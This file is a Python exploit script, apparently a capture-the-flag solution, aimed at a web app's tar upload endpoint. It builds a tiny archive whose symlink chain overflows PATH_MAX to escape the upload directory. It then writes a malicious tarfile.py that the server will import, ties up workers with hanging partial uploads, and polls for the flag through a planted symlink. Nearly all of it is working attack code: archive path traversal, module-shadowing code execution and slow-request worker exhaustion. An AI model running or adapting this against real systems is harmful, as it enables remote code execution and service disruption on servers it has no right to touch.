#!/usr/bin/env python3
import argparse
import io
import os
import socket
import ssl
import tarfile
import threading
import time
from urllib.parse import urlparse

# Keep this tiny: total multipart body must be <= 1024 bytes.
# /app/static is created by the tar itself before this file is imported.
TARFILE_PY = (
    b"import os\n"
    b"for n in os.listdir('/'):\n"
    b" if n[0]=='f':os.symlink('/'+n,'/app/static/flag')\n"
)

STEPS = 'abcdefghijklmno'        # 15 short symlink hops; enough for PATH_MAX, smaller body
COMP = 'd' * 255                 # max filename component, used as long realpath expansion
LONG = 'l' * 254                 # max filename component for final pathmax push


def parse_base(url: str):
    if '://' not in url:
        url = 'http://' + url
    u = urlparse(url)
    scheme = u.scheme or 'http'
    host = u.hostname
    if not host:
        raise SystemExit('bad URL')
    port = u.port or (443 if scheme == 'https' else 80)
    base_path = u.path.rstrip('/')
    return scheme, host, port, base_path, u.netloc


def open_sock(scheme: str, host: str, port: int, timeout: int = 12):
    s = socket.create_connection((host, port), timeout=timeout)
    if scheme == 'https':
        s = ssl.create_default_context().wrap_socket(s, server_hostname=host)
    s.settimeout(timeout)
    return s


def read_http_response(sock: socket.socket) -> bytes:
    out = bytearray()
    while True:
        try:
            b = sock.recv(4096)
        except socket.timeout:
            break
        if not b:
            break
        out.extend(b)
    return bytes(out)


def first_line(resp: bytes) -> str:
    head = resp.partition(b'\r\n\r\n')[0]
    return head.splitlines()[0].decode(errors='replace') if head else 'NO RESPONSE'


def build_tiny_pathmax_tgz(depth_to_root: int = 4) -> bytes:
    """Create a <=1KB multipart-compatible GNU tar.gz.

    Instead of storing huge physical paths like ddddd/.../b, this stores members
    through the short symlink chain a/b/c/... and creates the long target dirs as
    a/<255 d's>, a/b/<255 d's>, ... . That keeps the compressed tar small enough
    for Flask MAX_CONTENT_LENGTH=1024.
    """
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w:gz', compresslevel=9, format=tarfile.GNU_FORMAT) as tar:
        sp = ''

        # First real target directory for a -> dddd...
        ti = tarfile.TarInfo(COMP)
        ti.type = tarfile.DIRTYPE
        ti.mode = 0o755
        tar.addfile(ti)

        for i, ch in enumerate(STEPS):
            # Symlink: a -> dddd..., a/b -> dddd..., ...
            sym = os.path.join(sp, ch) if sp else ch
            ti = tarfile.TarInfo(sym)
            ti.type = tarfile.SYMTYPE
            ti.linkname = COMP
            ti.mode = 0o777
            tar.addfile(ti)
            sp = sym

            # Create the directory that the symlink target resolves to, but name
            # it via the short logical chain so the archive remains tiny.
            if i < len(STEPS) - 1:
                d = os.path.join(sp, COMP)
                ti = tarfile.TarInfo(d)
                ti.type = tarfile.DIRTYPE
                ti.mode = 0o755
                tar.addfile(ti)

        # Final symlink located beyond PATH_MAX after realpath expansion.
        esp = os.path.join(sp, LONG)
        ti = tarfile.TarInfo(esp)
        ti.type = tarfile.SYMTYPE
        ti.linkname = '../' * (len(STEPS) - 1) + '..'
        ti.mode = 0o777
        tar.addfile(ti)

        # Escape symlink: from /app/uploads/<uid>/<upid> to /
        ti = tarfile.TarInfo('escape')
        ti.type = tarfile.SYMTYPE
        ti.linkname = esp + ('/..' * depth_to_root)
        ti.mode = 0o777
        tar.addfile(ti)

        # Make /app/static, then write /app/tarfile.py.
        ti = tarfile.TarInfo('escape/app/static')
        ti.type = tarfile.DIRTYPE
        ti.mode = 0o775
        tar.addfile(ti)

        ti = tarfile.TarInfo('escape/app/tarfile.py')
        ti.type = tarfile.REGTYPE
        ti.size = len(TARFILE_PY)
        ti.mode = 0o664
        tar.addfile(ti, io.BytesIO(TARFILE_PY))

    return buf.getvalue()


def multipart_body(tgz: bytes, boundary: str = 'x') -> bytes:
    # No spaces in the header and no trailing CRLF after the close delimiter.
    # This saves bytes; final body should be exactly 1024 bytes with the default archive.
    return (
        f'--{boundary}\r\n'
        'Content-Disposition: form-data; name="file"; filename="x.tar"\r\n'
        '\r\n'
    ).encode() + tgz + f'\r\n--{boundary}--'.encode()


def upload(base_url: str, body: bytes, boundary: str = 'x') -> bytes:
    scheme, host, port, base_path, netloc = parse_base(base_url)
    s = open_sock(scheme, host, port, timeout=20)
    req = (
        f'POST {base_path}/untar HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        f'User-Agent: ctf\r\n'
        f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
        f'Content-Length: {len(body)}\r\n'
        f'Connection: close\r\n'
        f'\r\n'
    ).encode() + body
    s.sendall(req)
    resp = read_http_response(s)
    s.close()
    return resp


def http_get(base_url: str, path: str, timeout: int = 10):
    scheme, host, port, base_path, netloc = parse_base(base_url)
    s = open_sock(scheme, host, port, timeout=timeout)
    req = (
        f'GET {base_path}{path} HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        f'User-Agent: ctf\r\n'
        f'Connection: close\r\n'
        f'\r\n'
    ).encode()
    s.sendall(req)
    resp = read_http_response(s)
    s.close()
    head, _, data = resp.partition(b'\r\n\r\n')
    status = head.splitlines()[0].decode(errors='replace') if head else 'NO RESPONSE'
    return status, data


def hang_one(base_url: str, seconds: int, idx: int):
    scheme, host, port, base_path, netloc = parse_base(base_url)
    boundary = f'z{idx}'
    prefix = (
        f'--{boundary}\r\n'
        f'Content-Disposition:form-data;name=file;filename=hang.tar\r\n'
        f'\r\n'
    ).encode()
    req = (
        f'POST {base_path}/untar HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        f'User-Agent: ctf\r\n'
        f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
        f'Content-Length: 1000\r\n'
        f'Connection: keep-alive\r\n'
        f'\r\n'
    ).encode() + prefix + b'A'
    try:
        s = open_sock(scheme, host, port, timeout=10)
        s.sendall(req)
        time.sleep(seconds)
        try:
            s.close()
        except OSError:
            pass
    except Exception as e:
        print(f'[!] hang worker {idx}: {e}')


def hang_workers(base_url: str, workers: int, seconds: int):
    print(f'[+] hanging {workers} worker request(s) for {seconds}s')
    ts = []
    for i in range(workers):
        t = threading.Thread(target=hang_one, args=(base_url, seconds, i), daemon=True)
        t.start()
        ts.append(t)
        time.sleep(0.2)
    for t in ts:
        t.join()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('url')
    ap.add_argument('--skip-upload', action='store_true')
    ap.add_argument('--skip-hang', action='store_true')
    ap.add_argument('--workers', type=int, default=4)
    ap.add_argument('--hang', type=int, default=42)
    ap.add_argument('--tries', type=int, default=35)
    ap.add_argument('--depth', type=int, default=4)
    args = ap.parse_args()

    if not args.skip_upload:
        tgz = build_tiny_pathmax_tgz(args.depth)
        body = multipart_body(tgz)
        print(f'[+] tiny pathmax tar.gz size = {len(tgz)}')
        print(f'[+] multipart body size     = {len(body)}')
        if len(body) > 1024:
            raise SystemExit('[!] body is over 1024 bytes; do not send')
        resp = upload(args.url, body)
        print(f'[+] upload /untar => {first_line(resp)}')
        body_text = resp.partition(b'\r\n\r\n')[2]
        if body_text:
            print(body_text[:300].decode(errors='replace'))

    if not args.skip_hang:
        hang_workers(args.url, args.workers, args.hang)

    for i in range(args.tries):
        status, data = http_get(args.url, '/static/flag')
        print(f'[+] GET /static/flag try {i+1}/{args.tries}: {status}')
        if ' 200 ' in status and data:
            print(data.decode(errors='replace'))
            return
        time.sleep(2)

    print('[-] flag not ready.')
    print('    Nếu upload không còn 413 nhưng vẫn 404, chạy lại với --skip-upload --workers 8 --hang 70.')


if __name__ == '__main__':
    main()
